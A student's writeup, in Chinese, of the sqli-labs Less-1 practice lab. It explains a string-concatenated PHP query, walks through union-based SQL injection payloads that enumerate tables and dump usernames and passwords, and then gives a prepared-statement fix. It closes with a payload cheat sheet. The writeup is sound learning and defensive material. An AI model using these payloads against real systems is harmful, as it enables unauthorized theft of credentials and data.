# sqli-labs Less-1 Writeup

> 把【】里的提示替换成你自己的话；不确定的地方先空着，回头补。

- 日期：2026-12-19
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8 · sqli-labs
- 类型：字符型注入 / 联合查询注入
- 状态：【已完成 / 待复习】

## 1. 一句话结论

输入在网页URL，漏洞在于$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";让输入字符串被拼进SQL语句执行。


## 2. 源码定位

页面接收：`GET /sqli-labs/Less-1/?id=____`

关键代码：

20  $id=$_GET['id'];
29  $sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
30  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
31  $row = mysqli_fetch_array($result);    
...
36  echo 'Your Login name:'. $row['username'];
38  echo 'Your Password:' .$row['password'];

我的理解：

- `$_GET['id']`：___获取URL里面的ID___
- `SELECT * FROM users WHERE id='$id' LIMIT 0,1`：__返回所有列，从users表里查，过滤（只保留id等于待给定id值）导致漏洞，从第0条开始取一行___
- `mysqli_fetch_array(...)`：___只取第一行___
- 页面 echo 的两个字段：___回显2、3两列___

## 3. 复现步骤

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | 一切正常 | 页面能够被正常访问 |
| 2 | 加单引号 | `1'` | 只输出welcome | 单引号被识别提前结束，语句异常输出异常 |
| 3 | 注释掉尾巴 | `1' --+` | 一切正常 | URL里+会被解码成空格，--表示后面的全是注释，--+符合语句规范，正常输出 |
| 4 | 判断列数 | `1' order by 3 --+` / `1' order by 4 --+` | 3正常输出，4只有welcome | 只有三列，所以3正常输出，4语句错误 |
| 5 | 找回显位 | `-1' union select 1,2,3 --+` | username=2,password=3 | -1本身是没有输出结果的，但是union拼接上去一行123，此时输出的就是这一行的第二第三列，为2和3 |
| 6 | 查库名 | `-1' union select 1,database(),3 --+` | security,3 | 前半部分逻辑与123一样，但是select会使函数优先执行一遍，所以这里会显示数据库名 |
| 7 | 查表名 | `-1' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+ | emails,uagents,referers,users | security库里的四张表名 |
| 8 | 查列名 | `-1' union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users' --+ | USER,PASSWORD_ERRORS,PASSWORD_EXPIRATION_TIME,USER,CURRENT_CONNECTIONS,TOTAL_CONNECTIONS,id,username,password | 九个结果只有三个是需要的，原因后面会提 |
| 9 | 取数据 |` -1' union select 1,group_concat(username,0x3a,password),3 from users --+ | 13组账号与密码 | 0x3a是冒号的十六进制写法，使得输出结果为账号：密码的格式 |

## 4. 原理解释
1. 为什么 `?id=1'` 会出错？多出来的那个单引号做了什么？
   答：多出的单引号被SQL识别为提前结束的标识，使得后面语句全部异常无效
2. `--+` 里的 `+` 到数据库里变成了什么？为什么能把 `' LIMIT 0,1` 处理掉？
   答：空格。--表示从这里开始，后面全是注释，必须接空格，于是LIMIT 0,1被识别为注释了
3. `order by 3` 里的 3 是列名还是序号？为什么 `order by 4` 会失败？
   答：是序号，表示第三列。因为一共只有三列，不存在第四列，所以失败。
4. 为什么用 `-1` 而不是 `1`？如果页面把结果所有行都打印出来，会有什么不同？
   答：因为1是有查询结果的，由于只输出一行，所以不管后面union什么，都只会输出dumb，dumb。如果打印所有行的话，-1改为1永远会在前面多一个dumb,dumb。
5. `union select 1,2,3` 的 1、2、3 是什么？为什么必须是 3 个？
   答：是三个占位符，为了方便识别对应列数所以打成三个不同数字。必须是三个因为一共只有三列。
6. 第 8 步查 `users` 列名时，为什么结果里多出 `USER、PASSWORD_ERRORS、...`？怎么只留 `security.users`？
   答：用的条件是 where table_name='users'，没限定是哪个库。这台 MariaDB 里恰好还有两张同名的表，就一起输出了。改为`-1' union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+

## 5. 漏洞根因与修复

- 根因（一句话）：__$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";让输入字符串被拼进SQL语句执行__
- 修复：用预处理语句（按自己的理解写一段）
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'Your Login name: ' . $row['username'];
    echo '<br>';
    echo 'Your Password: ' . $row['password'];
} else {
    echo '用户不存在';
}
这样就能够prepare 固定语法，execute 只传数据。
- 其他加固：
  - 密码加盐哈希存储
  - 数据库账号只授业务库最小权限
  - 关闭报错回显 

## 6. 收获与遗留问题

- 收获：理解select where union等语句逻辑，也理解了每一句具体查询的应该是哪一行或是哪一列，以及哪一句决定了输出多少，进而理解因为只输出一行所以后面的需要全用-1.
- 回看：这个漏洞修复其实没有很仔细的明白其中几句，只是大概理解逻辑。
## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-1/`，按顺序从上往下，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 判断闭合 | `1'` |
| 注释掉尾巴 | `1' --+` |
| 数结果列数 | `1' order by 3 --+`（正常）/ `1' order by 4 --+`（为空） |
| 找会回显的列 | `-1' union select 1,2,3 --+` |
| 查当前库 | `-1' union select 1,database(),3 --+` |
| 查库里的表 | `-1' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+` |
| 查 `users` 的列（限定库） | `-1' union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+` |
| 一次拖出全部账号密码 | `-1' union select 1,group_concat(username,0x3a,password),3 from users --+` |

要点备忘：
- 闭合符号 `'`，结果 3 列，回显位是第 2、3 列，当前库 `security`；
- 必须用 `-1` 让前半句查空，union 那行才排到第一行被 `LIMIT 0,1` 取到；
- 修复是预处理语句（`prepare` + `?`），不是过滤单引号。
